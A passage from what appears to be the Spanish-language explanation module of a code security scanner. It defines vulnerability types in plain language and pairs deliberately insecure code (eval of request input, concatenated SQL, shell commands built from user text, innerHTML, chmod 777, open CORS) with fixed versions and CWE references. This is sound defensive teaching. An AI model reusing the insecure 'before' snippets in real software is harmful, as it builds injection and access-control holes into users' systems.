  [['repo-no-helmet', 'web-csp-unknown'], 'Sin estas instrucciones, otros fallos son mucho más fáciles de aprovechar, como el robo de sesiones.'],
  [['repo-no-rate-limit'], 'Nada impide probar contraseñas sin parar. El atacante prueba miles por minuto, o usa contraseñas filtradas en otras webs, hasta que una funciona.'],
  [['repo-no-gitignore'], 'No es un ataque en sí, sino lo que lo facilita: sin esta lista, es fácil subir por error archivos con claves o datos privados, que luego cualquiera puede descargar.'],
];
// La versión en inglés va en js/en/explain.js, con la clave del primer id de cada grupo
const PLAIN = Object.fromEntries(PLAIN_GROUPS.flatMap(([ids, text]) => ids.map((id) => [id, en ? PLAIN_EN[ids[0]] : text])));

// ───── Qué es ─────
// Primera frase de «¿Qué hemos encontrado?»: define en lenguaje llano el término técnico del título
// («Inyección SQL…», «XSS…»), al estilo de «What is SQL injection?» de PortSwigger.
const DEFINE_GROUPS = [
  [['secret-aws', 'secret-github', 'secret-stripe', 'secret-ai', 'secret-slack', 'secret-private-key', 'secret-db-url', 'secret-hardcoded', 'secret-jwt', 'secret-entropy', 'file-env', 'file-key', 'file-credentials', 'docker-secret-env'],
    'Un secreto expuesto es una contraseña, clave o token que ha quedado a la vista de quien pueda leer el código, y que permite utilizar un servicio en nombre de su propietario.'],
  [['secret-google'], 'Una clave de API identifica a un proyecto ante un servicio externo; si no está restringida, quien la copie puede usarla como si fuera ese proyecto.'],
  [['inj-eval', 'inj-new-function'], 'La inyección de código se produce cuando una aplicación ejecuta como instrucciones un texto que puede venir del exterior.'],
  [['inj-sql-template', 'inj-sql-concat', 'inj-sql-python', 'inj-sql-php', 'inj-sql-php-concat', 'inj-sql-php-interp'],
    'La inyección SQL se produce cuando los datos que escribe un usuario pasan a formar parte de la orden que recibe la base de datos, en lugar de tratarse solo como datos.'],
  [['inj-cmd-js', 'inj-cmd-py-shell', 'inj-cmd-py-os', 'inj-cmd-php', 'inj-cmd-php-var', 'inj-cmd-java', 'inj-cmd-go', 'inj-gha-script'],
    'La inyección de comandos se produce cuando un texto que puede escribir otra persona se incluye en una orden al sistema operativo, lo que le permite añadir órdenes propias.'],
  [['inj-nosql'], 'La inyección NoSQL se produce cuando los datos que envía un usuario se utilizan como filtro de la base de datos y, en lugar de valores, pueden contener condiciones.'],
  [['inj-regex-user'], 'Un ReDoS es una denegación de servicio mediante expresiones regulares: un texto preparado hace que una búsqueda tarde tanto que el servidor deja de responder.'],
  [['xss-php-interp', 'xss-php-echo', 'xss-innerhtml', 'xss-insertadjacent', 'xss-react', 'xss-vue', 'xss-document-write', 'xss-angular-bypass', 'xss-template-safe', 'xss-ruby'],
    'El cross-site scripting (XSS) se produce cuando una web muestra contenido sin neutralizarlo, y ese contenido incluye código que se ejecuta en el navegador de quien visita la página.'],
  [['ac-path-traversal-js', 'ac-path-traversal-py'], 'El path traversal se produce cuando una aplicación abre un archivo cuyo nombre procede del usuario, y este puede salir de la carpeta prevista para leer otros archivos del servidor.'],
  [['ac-php-include', 'ac-php-include-var'], 'La inclusión de archivos (LFI) se produce cuando una web en PHP carga y ejecuta un archivo cuyo nombre puede decidir el usuario.'],
  [['ac-ssrf'], 'La falsificación de peticiones del lado del servidor (SSRF) se produce cuando el servidor visita una dirección que elige el usuario, que puede utilizarlo para llegar a sistemas internos no accesibles desde fuera.'],
  [['ac-open-redirect'], 'Una redirección abierta se produce cuando una web envía al visitante a una dirección indicada en el propio enlace, sin comprobar que sea de la misma web.'],
  [['ac-csrf-disabled'], 'La falsificación de peticiones entre sitios (CSRF) se produce cuando otra web consigue que el navegador de los usuarios realice acciones en la propia, aprovechando que tienen la sesión iniciada.'],
  [['ac-firebase-open', 'ac-public-bucket', 'api-admin-no-auth'], 'Un fallo de control de acceso se produce cuando una aplicación no comprueba correctamente quién puede ver o modificar cada recurso.'],
  [['api-bola-js', 'api-bola-py'], 'Una referencia directa insegura a objetos (IDOR) se produce cuando basta con cambiar un número en la petición para ver datos de otra persona, porque no se comprueba a quién pertenecen.'],
  [['ac-chmod-777', 'ac-gha-permissions', 'cfg-docker-privileged', 'docker-root'], 'El principio de mínimo privilegio establece que cada componente debe tener solo los permisos que necesita: con más, cualquier fallo en él causa mucho más daño.'],
  [['cfg-cors-any', 'cfg-cors-default'], 'CORS es el mecanismo que determina qué otras webs pueden leer, desde el navegador, las respuestas de un servidor; si está demasiado abierto, cualquier web puede hacerlo.'],
  [['cfg-flask-debug', 'cfg-debug-true'], 'El modo debug está pensado para el desarrollo: muestra detalles internos de la aplicación que nunca deberían verse en una web publicada.'],
  [['cfg-php-errors', 'exc-stack-leak'], 'Una fuga de información se produce cuando una aplicación muestra detalles internos, como rutas, versiones o configuración, que ayudan a un atacante a preparar otros ataques.'],
  [['cfg-allowed-hosts'], 'El envenenamiento de la cabecera Host se produce cuando una aplicación confía en el dominio que indica cada petición, un dato que cualquiera puede falsificar.'],
  [['cfg-cookie-insecure'], 'La cookie de sesión es lo que mantiene a cada usuario con la sesión iniciada; el navegador ofrece opciones para protegerla, pero deben activarse explícitamente.'],
  [['cfg-dir-listing'], 'El listado de directorios es una función del servidor web que, cuando una carpeta no tiene página propia, muestra la lista de todo lo que contiene.'],
  [['cfg-open-ssh'], 'Un puerto de administración es un punto de acceso para gestionar una máquina a distancia; abierto a todo Internet, cualquiera puede intentar entrar por él.'],
  [['crypto-tls-off', 'mob-ssl-error-proceed', 'mob-trust-all-certs'], 'La verificación de certificados es la comprobación que realiza una conexión cifrada para asegurarse de que se comunica con el servidor auténtico y no con un impostor.'],
  [['crypto-http', 'mob-android-cleartext', 'mob-ios-ats', 'web-no-https', 'web-mixed', 'web-form-http'], 'El tráfico sin cifrar es información que viaja por Internet tal cual, de forma que cualquiera en la misma red puede leerla o modificarla.'],
  [['crypto-weak-hash'], 'Un hash es una huella digital de un dato que sirve para guardar contraseñas o comprobar que un archivo no ha cambiado; los algoritmos antiguos ya no resisten la capacidad de los ordenadores actuales.'],
  [['crypto-weak-cipher'], 'Un cifrado débil es un método de cifrado antiguo o mal configurado que hoy puede romperse con medios al alcance de cualquiera.'],
  [['crypto-weak-random'], 'La aleatoriedad predecible se produce cuando se generan códigos, tokens o contraseñas con números que parecen aleatorios, pero que se pueden adivinar.'],
  [['auth-jwt-none', 'auth-jwt-noverify', 'auth-jwt-decode-js', 'auth-jwt-weak-secret'], 'Un JWT es el token que identifica a un usuario tras iniciar sesión; su firma es lo único que impide que alguien lo modifique o fabrique uno falso.'],
  [['auth-default-creds'], 'Las credenciales por defecto son usuarios y contraseñas que vienen de fábrica y que están publicados en Internet.'],
  [['int-pickle', 'int-yaml', 'int-php-unserialize', 'int-java-deser', 'int-node-serialize'], 'La deserialización insegura se produce cuando una aplicación reconstruye datos del exterior en un formato que puede contener instrucciones.'],
  [['int-sri'], 'La verificación de integridad (SRI) es una huella que la web indica para cada archivo que carga de otro servidor, y que el navegador comprueba antes de ejecutarlo.'],
  [['int-gha-unpinned', 'int-gha-prt', 'docker-add-url', 'docker-latest', 'repo-no-lockfile', 'deps-wildcard', 'deps-unpinned-py', 'repo-no-dep-updates'],
    'La cadena de suministro es todo el código de terceros del que depende un proyecto, como librerías, imágenes o acciones; si una pieza cambia o se manipula, el problema llega al proyecto.'],
  [['dep-vulnerable'], 'Una dependencia vulnerable es una librería que utiliza el proyecto y que tiene fallos de seguridad ya publicados.'],
  [['log-sensitive'], 'Los logs son los registros de actividad de la aplicación; suelen copiarse a muchos sistemas y los consultan más personas que la base de datos.'],
  [['exc-empty-catch', 'exc-bare-except'], 'Capturar un error es decidir qué hace el programa cuando algo falla; si lo ignora en silencio, los fallos pasan desapercibidos, también los de seguridad.'],
  [['mob-android-debuggable'], 'Una app depurable es una app en modo de pruebas, que permite inspeccionarla y modificar su comportamiento mientras funciona.'],
  [['mob-android-backup'], 'La copia de seguridad de Android puede incluir los datos privados de cada app, y esa copia puede extraerse del móvil con un cable.'],
  [['mob-android-provider-exported'], 'Un ContentProvider es el componente de una app Android que comparte datos con otras apps del mismo móvil.'],
  [['mob-webview-js-bridge', 'mob-webview-file-access'], 'Una WebView es una ventana dentro de la app que muestra páginas web; lo que esas páginas pueden hacer dentro de la app depende de su configuración.'],
  [['mob-world-readable', 'mob-insecure-storage', 'mob-ios-keychain-always'], 'El almacenamiento inseguro se produce cuando una app guarda datos sensibles en el móvil de forma que otras apps, o quien tenga el teléfono, pueden leerlos.'],
  [['mob-no-obfuscation'], 'Ofuscar el código es transformarlo al compilar la app para que, si alguien la descarga, le resulte difícil entender cómo funciona.'],
  [['api-mass-assign-js', 'api-mass-assign-rails', 'api-mass-assign-php'], 'La asignación masiva se produce cuando una aplicación guarda todos los campos que llegan en una petición, incluidos los que el usuario no debería poder cambiar.'],
  [['api-serializer-all-fields'], 'La exposición excesiva de datos se produce cuando una API devuelve o acepta más campos de los necesarios, incluidos algunos internos.'],
  [['api-unbounded-limit', 'api-graphql-no-limits'], 'El consumo de recursos sin límite se produce cuando una sola petición puede exigir tanto trabajo que deja al servidor sin capacidad para atender a los demás.'],
  [['api-graphql-introspection'], 'La introspección es una función de GraphQL que devuelve el mapa completo de todo lo que se puede pedir a la API.'],
  [['file-db'], 'Una fuga de datos se produce cuando información privada, como los datos de los usuarios, queda al alcance de quien no debería verla.'],
  [['repo-no-security-md'], 'Una política de divulgación de vulnerabilidades explica a quien encuentre un fallo cómo comunicarlo en privado antes de hacerlo público.'],
  [['repo-no-helmet', 'web-csp-unknown'], 'Las cabeceras de seguridad HTTP son instrucciones que una web envía al navegador para protegerse, por ejemplo, de qué sitios aceptar scripts.'],
  [['repo-no-rate-limit'], 'Un ataque de fuerza bruta consiste en probar contraseñas una tras otra, de forma automática, hasta acertar.'],
  [['repo-no-gitignore'], 'El archivo .gitignore es la lista de archivos que Git no debe subir nunca al repositorio.'],
];
const DEFINE = Object.fromEntries(DEFINE_GROUPS.flatMap(([ids, text]) => ids.map((id) => [id, en ? DEFINE_EN[ids[0]] : text])));

export const EXPLAIN = {
  // ───────────── Secretos ─────────────
  'secret-aws': {
    code: [ex('js', `
      const s3 = new S3Client({
        credentials: { accessKeyId: "AKIA…", secretAccessKey: "wJalr…" },
      });
    `, `
      // El SDK lee las credenciales del entorno o del rol IAM del servidor
      const s3 = new S3Client({ region: process.env.AWS_REGION });
    `), ex('py', `
      s3 = boto3.client("s3", aws_access_key_id="AKIA…", aws_secret_access_key="wJalr…")
    `, `
      # boto3 usa AWS_ACCESS_KEY_ID / AWS_SECRET_ACCESS_KEY del entorno, o el rol IAM
      s3 = boto3.client("s3")
    `)],
    refs: [CWE(798, 'credenciales escritas en el código'), R.secrets],
  },
  'secret-github': {
    code: [ex('yaml', `
      - run: git clone https://ghp_AbC123…@github.com/org/privado.git
    `, `
      - run: git clone https://x-access-token:\${GH_TOKEN}@github.com/org/privado.git
        env:
          GH_TOKEN: \${{ secrets.GH_TOKEN }}   # guardado en Settings → Secrets
    `), ex('js', `
      const octokit = new Octokit({ auth: "ghp_AbC123…" });
    `, `
      const octokit = new Octokit({ auth: process.env.GITHUB_TOKEN });
    `)],
    refs: [CWE(798, 'credenciales escritas en el código'), R.secrets],
  },
  'secret-stripe': {
    code: [ex('js', `
      const stripe = require("stripe")("sk_live_51H…");
    `, `
      // Solo en el servidor; en el navegador usa la clave publicable (pk_…)
      const stripe = require("stripe")(process.env.STRIPE_SECRET_KEY);
    `)],
    refs: [CWE(798, 'credenciales escritas en el código'), R.secrets],
  },
  'secret-ai': {
    code: [ex('js', `
      // En el navegador: cualquiera puede verla en las herramientas de desarrollo
      const client = new OpenAI({ apiKey: "sk-proj-…", dangerouslyAllowBrowser: true });
    `, `
      // En tu servidor; el navegador llama a tu API, no al proveedor
      const client = new OpenAI({ apiKey: process.env.OPENAI_API_KEY });
    `), ex('py', `
      client = anthropic.Anthropic(api_key="sk-ant-…")
    `, `
      client = anthropic.Anthropic()  # lee ANTHROPIC_API_KEY del entorno
    `)],
    refs: [CWE(798, 'credenciales escritas en el código'), R.secrets],
  },
  'secret-slack': {
    code: [ex('js', `
      const app = new App({ token: "xoxb-123-456-abc" });
    `, `
      const app = new App({ token: process.env.SLACK_BOT_TOKEN });
    `)],
    refs: [CWE(798, 'credenciales escritas en el código'), R.secrets],
  },
  'secret-google': {
    code: [ex('js', `
      // Clave sin restricciones en Google Cloud Console
      const key = "AIzaSy…";
    `, `
      // Si debe estar en el navegador: restríngela por dominio y por API en
      // Google Cloud Console → Credenciales. Si no, muévela al servidor:
      const key = process.env.GOOGLE_API_KEY;
    `)],
    refs: [CWE(798, 'credenciales escritas en el código'), R.secrets],
  },
  'secret-private-key': {
    code: [ex('text', `
      deploy/
        id_rsa            ← clave privada en el repositorio
        server.key
    `, `
      # .gitignore
      *.pem
      *.key
      id_rsa*
      # La clave vive en el servidor o en un gestor de secretos (Vault, AWS Secrets Manager)
    `)],
    refs: [CWE(321, 'clave criptográfica escrita en el código'), R.keys, R.secrets],
  },
  'secret-db-url': {
    code: [ex('js', `
      const pool = new Pool({ connectionString: "postgres://admin:S3cr3t@db.miapp.com/app" });
    `, `
      const pool = new Pool({ connectionString: process.env.DATABASE_URL });
    `), ex('py', `
      engine = create_engine("postgresql://admin:S3cr3t@db.miapp.com/app")
    `, `
      engine = create_engine(os.environ["DATABASE_URL"])
    `)],
    refs: [CWE(798, 'credenciales escritas en el código'), R.secrets],
  },
  'secret-hardcoded': {
    code: [ex('js', `
      const API_KEY = "a8f5f167f44f4964e6c998dee827110c";
    `, `
      const API_KEY = process.env.API_KEY;
      if (!API_KEY) throw new Error("Falta la variable de entorno API_KEY");
    `), ex('py', `
      SECRET_KEY = "django-insecure-8f7a6sd5f4as3d2f1"
    `, `
      SECRET_KEY = os.environ["SECRET_KEY"]
    `), ex('java', `
      String password = "S3cr3tP4ss!";
    `, `
      String password = System.getenv("DB_PASSWORD");
    `), ex('php', `
      $password = "S3cr3tP4ss!";
    `, `
      $password = getenv("DB_PASSWORD");
    `)],
    refs: [CWE(798, 'credenciales escritas en el código'), R.secrets],
  },
  'secret-jwt': {
    code: [ex('js', `
      const token = "eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiJhZG1pbiJ9.sx…";
    `, `
      // En pruebas, genera un token falso con un secreto de pruebas
      const token = jwt.sign({ sub: "test-user" }, "secreto-de-tests", { expiresIn: "5m" });
    `)],
    refs: [CWE(798, 'credenciales escritas en el código'), R.jwt],
  },
  'secret-entropy': {
    code: [ex('env', `
      # config.properties
      api.secret=q8Zt4vLr9Xw2Ny7Kp3Hs6Bd1Fj5Gm0Tc
    `, `
      # config.properties: el valor real llega del entorno
      api.secret=\${API_SECRET}
    `)],
    refs: [CWE(798, 'credenciales escritas en el código'), R.secrets],
  },

  // ───────────── Inyección ─────────────
  'inj-eval': {
    code: [ex('js', `
      const result = eval(req.query.expr);
      const config = eval("(" + texto + ")");
    `, `
      const config = JSON.parse(texto);          // para datos
      const ops = { sumar: (a, b) => a + b };    // para elegir una acción
      const result = ops[req.query.op]?.(a, b);
    `), ex('py', `
      result = eval(request.args["expr"])
    `, `
      import ast
      value = ast.literal_eval(texto)  # solo admite literales: números, listas, dicts…
    `), ex('php', `
      eval('$total = ' . $_GET["expr"] . ';');
    `, `
      $ops = ["sumar" => fn($a, $b) => $a + $b];
      $total = isset($ops[$op]) ? $ops[$op]($a, $b) : null;
    `)],
    refs: [CWE(95, 'inyección de código (eval)'), R.codeInjection],
  },
  'inj-new-function': {
    code: [ex('js', `
      const fn = new Function("a", "b", "return " + formula);
    `, `
      // Lista cerrada de operaciones permitidas
      const FORMULAS = { suma: (a, b) => a + b, media: (a, b) => (a + b) / 2 };
      const fn = FORMULAS[nombre];
    `)],
    refs: [CWE(95, 'inyección de código (eval)'), R.codeInjection],
  },
  'inj-sql-template': { ...SQLI, code: [ex('js', `
      db.query(\`SELECT * FROM users WHERE id = \${req.params.id}\`);
    `, `
      db.query("SELECT * FROM users WHERE id = $1", [req.params.id]);
      // o con un ORM: User.findByPk(req.params.id)
    `)] },
  'inj-sql-concat': { ...SQLI, code: [ex('java', `
      String q = "SELECT * FROM users WHERE name = '" + name + "'";
      ResultSet rs = stmt.executeQuery(q);
    `, `
      PreparedStatement ps = conn.prepareStatement("SELECT * FROM users WHERE name = ?");
      ps.setString(1, name);
      ResultSet rs = ps.executeQuery();
    `), ex('cs', `
      var cmd = new SqlCommand("SELECT * FROM Users WHERE Name = '" + name + "'", conn);
    `, `
      var cmd = new SqlCommand("SELECT * FROM Users WHERE Name = @name", conn);
      cmd.Parameters.AddWithValue("@name", name);
    `), ex('py', `
      cursor.execute("SELECT * FROM users WHERE name = '" + name + "'")
    `, `
      cursor.execute("SELECT * FROM users WHERE name = %s", (name,))
    `), ex('js', `
      db.query("SELECT * FROM users WHERE name = '" + name + "'");
    `, `
      db.query("SELECT * FROM users WHERE name = ?", [name]);
    `), ex('go', `
      rows, err := db.Query("SELECT * FROM users WHERE name = '" + name + "'")
    `, `
      rows, err := db.Query("SELECT * FROM users WHERE name = $1", name)
    `), ex('rb', `
      User.where("name = '" + params[:name] + "'")
    `, `
      User.where(name: params[:name])
    `)] },
  'inj-sql-python': { ...SQLI, code: [ex('py', `
      cursor.execute(f"SELECT * FROM users WHERE id = {user_id}")
      User.objects.raw("SELECT * FROM app_user WHERE email = '%s'" % email)
    `, `
      cursor.execute("SELECT * FROM users WHERE id = %s", (user_id,))
      User.objects.raw("SELECT * FROM app_user WHERE email = %s", [email])
    `)] },
  'inj-sql-php': { ...SQLI, code: [sqlPhp] },
  'inj-sql-php-concat': { ...SQLI, code: [ex('php', `
      $sql = "SELECT * FROM products WHERE category = '" . $cat . "'";
      $result = $conn->query($sql);
    `, `
      $stmt = $pdo->prepare("SELECT * FROM products WHERE category = ?");
      $stmt->execute([$cat]);
    `)] },
  'inj-sql-php-interp': { ...SQLI, code: [ex('php', `
      $result = $conn->query("SELECT * FROM users WHERE email = '$email'");
    `, `
      $stmt = $pdo->prepare("SELECT * FROM users WHERE email = ?");
      $stmt->execute([$email]);
    `)] },
  'inj-cmd-js': { ...CMDI, code: [cmdJs] },
  'inj-cmd-py-shell': { ...CMDI, code: [cmdPy] },
  'inj-cmd-py-os': { ...CMDI, code: [ex('py', `
      os.system("convert " + filename + " out.png")
    `, `
      subprocess.run(["convert", filename, "out.png"], check=True)
    `)] },
  'inj-cmd-php': { ...CMDI, code: [cmdPhp] },
  'inj-cmd-php-var': { ...CMDI, code: [ex('php', `
      $out = shell_exec("ping -c 1 " . $target);
    `, `
      $ip = filter_var($target, FILTER_VALIDATE_IP);
      if ($ip === false) { throw new InvalidArgumentException("IP no válida"); }
      $out = shell_exec("ping -c 1 " . escapeshellarg($ip));
    `)] },
  'inj-cmd-java': { ...CMDI, code: [ex('java', `
      Runtime.getRuntime().exec("ping -c 1 " + host);
    `, `
      if (!host.matches("[\\\\w.-]+")) throw new IllegalArgumentException("host no válido");
      new ProcessBuilder("ping", "-c", "1", host).start();
    `)] },
  'inj-cmd-go': { ...CMDI, code: [ex('go', `
      exec.Command("sh", "-c", "ping -c 1 "+host).Run()
    `, `
      exec.Command("ping", "-c", "1", host).Run() // sin shell: host es un argumento
    `)] },
  'inj-nosql': {
    code: [ex('js', `
      const user = await User.findOne(req.body);
      const user2 = await User.findOne({ email: req.body.email, password: req.body.password });
    `, `
      const email = String(req.body.email ?? "");
      const user = await User.findOne({ email });
      const ok = user && await bcrypt.compare(String(req.body.password ?? ""), user.passwordHash);
    `)],
    refs: [CWE(943, 'inyección en consultas de datos (NoSQL)'), R.nosql],
  },
  'inj-regex-user': {
    code: [ex('js', `
      const re = new RegExp(req.query.q, "i");
      const results = items.filter((i) => re.test(i.name));
    `, `
      const q = String(req.query.q ?? "").toLowerCase();
      const results = items.filter((i) => i.name.toLowerCase().includes(q));
      // Si necesitas RegExp, escapa el texto: q.replace(/[.*+?^\${}()|[\\]\\\\]/g, "\\\\$&")
    `)],
    refs: [CWE(1333, 'expresiones regulares ineficientes (ReDoS)'), R.redos],
  },
  'inj-gha-script': {
    code: [ex('yaml', `
      - run: echo "Nueva issue: \${{ github.event.issue.title }}"
    `, `
      - run: echo "Nueva issue: $TITLE"
        env:
          TITLE: \${{ github.event.issue.title }}   # llega como dato, no como código
    `)],
    refs: [CWE(78, 'inyección de comandos del sistema'), R.ghaHardening, R.cicd],
  },

  // ───────────── XSS ─────────────
  'xss-php-interp': { ...XSS, code: [ex('php', `
      echo "<input value='$_GET[q]'>";
    `, `
      $q = htmlspecialchars($_GET["q"] ?? "", ENT_QUOTES, "UTF-8");
      echo "<input value='$q'>";
    `)] },
  'xss-php-echo': { ...XSS, code: [xssPhp] },
  'xss-innerhtml': { ...XSS, refs: [CWE(79, 'Cross-site Scripting (XSS)'), R.domxss], code: [ex('js', `
      el.innerHTML = "Hola, " + user.name;
    `, `
      el.textContent = "Hola, " + user.name;          // solo texto
      el.innerHTML = DOMPurify.sanitize(htmlDelCms);  // si de verdad necesitas HTML
    `)] },
  'xss-insertadjacent': { ...XSS, refs: [CWE(79, 'Cross-site Scripting (XSS)'), R.domxss], code: [ex('js', `
      list.insertAdjacentHTML("beforeend", \`<li>\${comment.text}</li>\`);
    `, `
      const li = document.createElement("li");
      li.textContent = comment.text;
      list.append(li);
    `)] },
  'xss-react': { ...XSS, code: [ex('js', `
      <div dangerouslySetInnerHTML={{ __html: post.body }} />
    `, `
      <div>{post.body}</div>
      {/* Si debe ser HTML: */}
      <div dangerouslySetInnerHTML={{ __html: DOMPurify.sanitize(post.body) }} />
    `)] },
  'xss-vue': { ...XSS, code: [ex('html', `
      <div v-html="comment.body"></div>
    `, `
      <div>{{ comment.body }}</div>
      <!-- Si debe ser HTML: v-html="DOMPurify.sanitize(comment.body)" -->
    `)] },
  'xss-document-write': { ...XSS, refs: [CWE(79, 'Cross-site Scripting (XSS)'), R.domxss], code: [ex('js', `
      document.write("<h1>" + location.hash.slice(1) + "</h1>");
    `, `
      const h1 = document.createElement("h1");
      h1.textContent = decodeURIComponent(location.hash.slice(1));
      document.body.append(h1);
    `)] },
  'xss-angular-bypass': { ...XSS, code: [ex('js', `
      this.html = this.sanitizer.bypassSecurityTrustHtml(comment.body);
    `, `
      // Deja que Angular lo sanee: [innerHTML]="comment.body"
      this.html = comment.body;
    `)] },
  'xss-template-safe': { ...XSS, code: [ex('html', `
      <p>{{ user.bio|safe }}</p>
    `, `
      <p>{{ user.bio }}</p>
      {# Si debe permitir algo de HTML, sanéalo antes en Python: nh3.clean(bio) #}
    `), ex('py', `
      return mark_safe(f"<b>{user.name}</b>")
    `, `
      from django.utils.html import format_html
      return format_html("<b>{}</b>", user.name)   # escapa user.name
    `)] },
  'xss-ruby': { ...XSS, code: [ex('rb', `
      <%= raw @comment.body %>
      <%= @comment.body.html_safe %>
    `, `
      <%= @comment.body %>
      <%= sanitize @comment.body, tags: %w[b i a p], attributes: %w[href] %>
    `)] },

  // ───────────── Control de acceso ─────────────
  'ac-path-traversal-js': { ...PATH, code: [ex('js', `
      res.sendFile(path.join(__dirname, "uploads", req.query.file));
    `, `
      const base = path.join(__dirname, "uploads");
      const file = path.resolve(base, path.basename(String(req.query.file)));
      if (!file.startsWith(base + path.sep)) return res.status(400).end();
      res.sendFile(file);
    `)] },
  'ac-path-traversal-py': { ...PATH, code: [ex('py', `
      return send_file(os.path.join("uploads", request.args["file"]))
    `, `
      from flask import send_from_directory
      from werkzeug.utils import secure_filename
      return send_from_directory("uploads", secure_filename(request.args["file"]))
    `)] },
  'ac-php-include': {
    code: [ex('php', `
      include $_GET["page"] . ".php";
    `, `
      $pages = ["inicio" => "inicio.php", "contacto" => "contacto.php"];
      include $pages[$_GET["page"] ?? "inicio"] ?? "404.php";
    `)],
    refs: [CWE(98, 'include de archivos controlado por el usuario'), R.pathTraversal],
  },
  'ac-php-include-var': {
    code: [ex('php', `
      include $template;
    `, `
      $allowed = ["header", "footer", "sidebar"];
      if (!in_array($template, $allowed, true)) { throw new Exception("Plantilla no permitida"); }
      include __DIR__ . "/templates/$template.php";
    `)],
    refs: [CWE(98, 'include de archivos controlado por el usuario'), R.input],
  },
  'ac-ssrf': {
    code: [ex('js', `
      const r = await fetch(req.query.url);
    `, `
      const url = new URL(String(req.query.url));
      const ALLOWED = new Set(["api.partner.com", "cdn.miapp.com"]);
      if (url.protocol !== "https:" || !ALLOWED.has(url.hostname)) return res.status(400).end();
      const r = await fetch(url, { redirect: "error" });
    `), ex('py', `
      r = requests.get(request.args["url"])
    `, `
      from urllib.parse import urlparse
      ALLOWED = {"api.partner.com", "cdn.miapp.com"}
      u = urlparse(request.args["url"])
      if u.scheme != "https" or u.hostname not in ALLOWED:
          abort(400)
      r = requests.get(u.geturl(), allow_redirects=False, timeout=5)
    `)],
    refs: [CWE(918, 'Server-Side Request Forgery (SSRF)'), R.ssrf],
  },
  'ac-open-redirect': {
    code: [ex('js', `
      res.redirect(req.query.next);
    `, `
      const next = String(req.query.next ?? "/");
      // Solo rutas internas: empiezan por "/" pero no por "//" ni "/\\"
      res.redirect(/^\\/(?![\\/\\\\])/.test(next) ? next : "/");
    `), ex('py', `
      return redirect(request.args.get("next"))
    `, `
      from django.utils.http import url_has_allowed_host_and_scheme
      nxt = request.GET.get("next", "/")
      if not url_has_allowed_host_and_scheme(nxt, allowed_hosts={request.get_host()}):
          nxt = "/"
      return redirect(nxt)
    `), ex('php', `
      header("Location: " . $_GET["url"]);
    `, `
      $url = $_GET["url"] ?? "/";
      if (!preg_match('#^/(?![/\\\\\\\\])#', $url)) { $url = "/"; }
      header("Location: " . $url);
    `)],
    refs: [CWE(601, 'redirección abierta'), R.redirect],
  },
  'ac-csrf-disabled': {
    code: [ex('py', `
      @csrf_exempt
      def cambiar_email(request): ...
    `, `
      # Quita @csrf_exempt y añade {% csrf_token %} en el formulario
      def cambiar_email(request): ...
    `), ex('java', `
      http.csrf().disable();
    `, `
      // Spring Security: CSRF activo (por defecto) para sesiones con cookie
      http.csrf(csrf -> csrf.csrfTokenRepository(CookieCsrfTokenRepository.withHttpOnlyFalse()));
    `)],
    refs: [CWE(352, 'Cross-Site Request Forgery (CSRF)'), R.csrf],
  },
  'ac-firebase-open': {
    code: [ex('rules', `
      service cloud.firestore {
        match /databases/{db}/documents {
          match /{document=**} { allow read, write: if true; }
        }
      }
    `, `
      service cloud.firestore {
        match /databases/{db}/documents {
          match /users/{userId} {
            allow read, write: if request.auth != null && request.auth.uid == userId;
          }
        }
      }
    `)],
    refs: [CWE(284, 'control de acceso incorrecto'), R.firebase],
  },
  'ac-public-bucket': {
    code: [ex('tf', `
      resource "aws_s3_bucket_acl" "uploads" {
        bucket = aws_s3_bucket.uploads.id
        acl    = "public-read"
      }
    `, `
      resource "aws_s3_bucket_public_access_block" "uploads" {
        bucket                  = aws_s3_bucket.uploads.id
        block_public_acls       = true
        block_public_policy     = true
        ignore_public_acls      = true
        restrict_public_buckets = true
      }
      # Para compartir un archivo: URL firmada con caducidad
    `)],
    refs: [CWE(732, 'permisos incorrectos en un recurso crítico'), R.iac],
  },
  'ac-chmod-777': {
    code: [ex('sh', `
      chmod -R 777 /var/www/app
    `, `
      chown -R app:app /var/www/app
      find /var/www/app -type d -exec chmod 755 {} +
      find /var/www/app -type f -exec chmod 644 {} +
    `)],
    refs: [CWE(732, 'permisos incorrectos en un recurso crítico')],
  },
  'ac-gha-permissions': {
    code: [ex('yaml', `
      permissions: write-all
    `, `
      permissions:
        contents: read        # lo mínimo; añade solo lo que el job necesite
    `)],
    refs: [CWE(250, 'ejecución con privilegios innecesarios'), R.ghaHardening],
  },

  // ───────────── Configuración ─────────────
  'cfg-cors-any': {
    code: [ex('js', `
      app.use(cors({ origin: true, credentials: true }));
    `, `
      app.use(cors({ origin: ["https://miapp.com", "https://admin.miapp.com"], credentials: true }));
    `), ex('py', `
      CORS(app, origins="*", supports_credentials=True)
    `, `
      CORS(app, origins=["https://miapp.com"], supports_credentials=True)
    `)],
    refs: [CWE(942, 'política CORS permisiva'), R.headers],
  },
  'cfg-cors-default': {
    code: [ex('js', `
      app.use(cors());
    `, `
      app.use(cors({ origin: "https://miapp.com" }));
    `)],
    refs: [CWE(942, 'política CORS permisiva'), R.headers],
  },
  'cfg-flask-debug': {
    ...DEBUG,
    code: [ex('py', `
      app.run(debug=True)
    `, `
      # Depuración solo en tu máquina: FLASK_DEBUG=1 flask run
      # En producción: gunicorn app:app
      app.run(debug=os.environ.get("FLASK_DEBUG") == "1")
    `)],
  },
  'cfg-debug-true': { ...DEBUG, code: [ex('py', `
      DEBUG = True
    `, `
      DEBUG = os.environ.get("DJANGO_DEBUG") == "1"
    `), ex('env', `
      APP_DEBUG=true
    `, `
      # .env de producción
      APP_DEBUG=false
    `)] },
  'cfg-allowed-hosts': {
    code: [ex('py', `
      ALLOWED_HOSTS = ["*"]
    `, `
      ALLOWED_HOSTS = ["miapp.com", "www.miapp.com"]
    `)],
    refs: [CWE(640, 'mecanismo débil de recuperación de contraseña'), R.django],
  },
  'cfg-cookie-insecure': {
    code: [ex('js', `
      app.use(session({ secret, cookie: { httpOnly: false, secure: false } }));
    `, `
      app.use(session({ secret, cookie: { httpOnly: true, secure: true, sameSite: "lax" } }));
    `), ex('py', `
      SESSION_COOKIE_SECURE = False
    `, `
      SESSION_COOKIE_SECURE = True
      SESSION_COOKIE_HTTPONLY = True
      SESSION_COOKIE_SAMESITE = "Lax"
    `)],
    refs: [CWE(614, 'cookie sensible sin el atributo Secure'), CWE(1004, 'cookie sensible sin HttpOnly'), R.session],
  },
  'cfg-dir-listing': {
    code: [ex('nginx', `
      location /uploads/ { autoindex on; }
    `, `
      location /uploads/ { autoindex off; }
      # Apache (.htaccess): Options -Indexes
    `)],
    refs: [CWE(548, 'listado de directorios expuesto')],
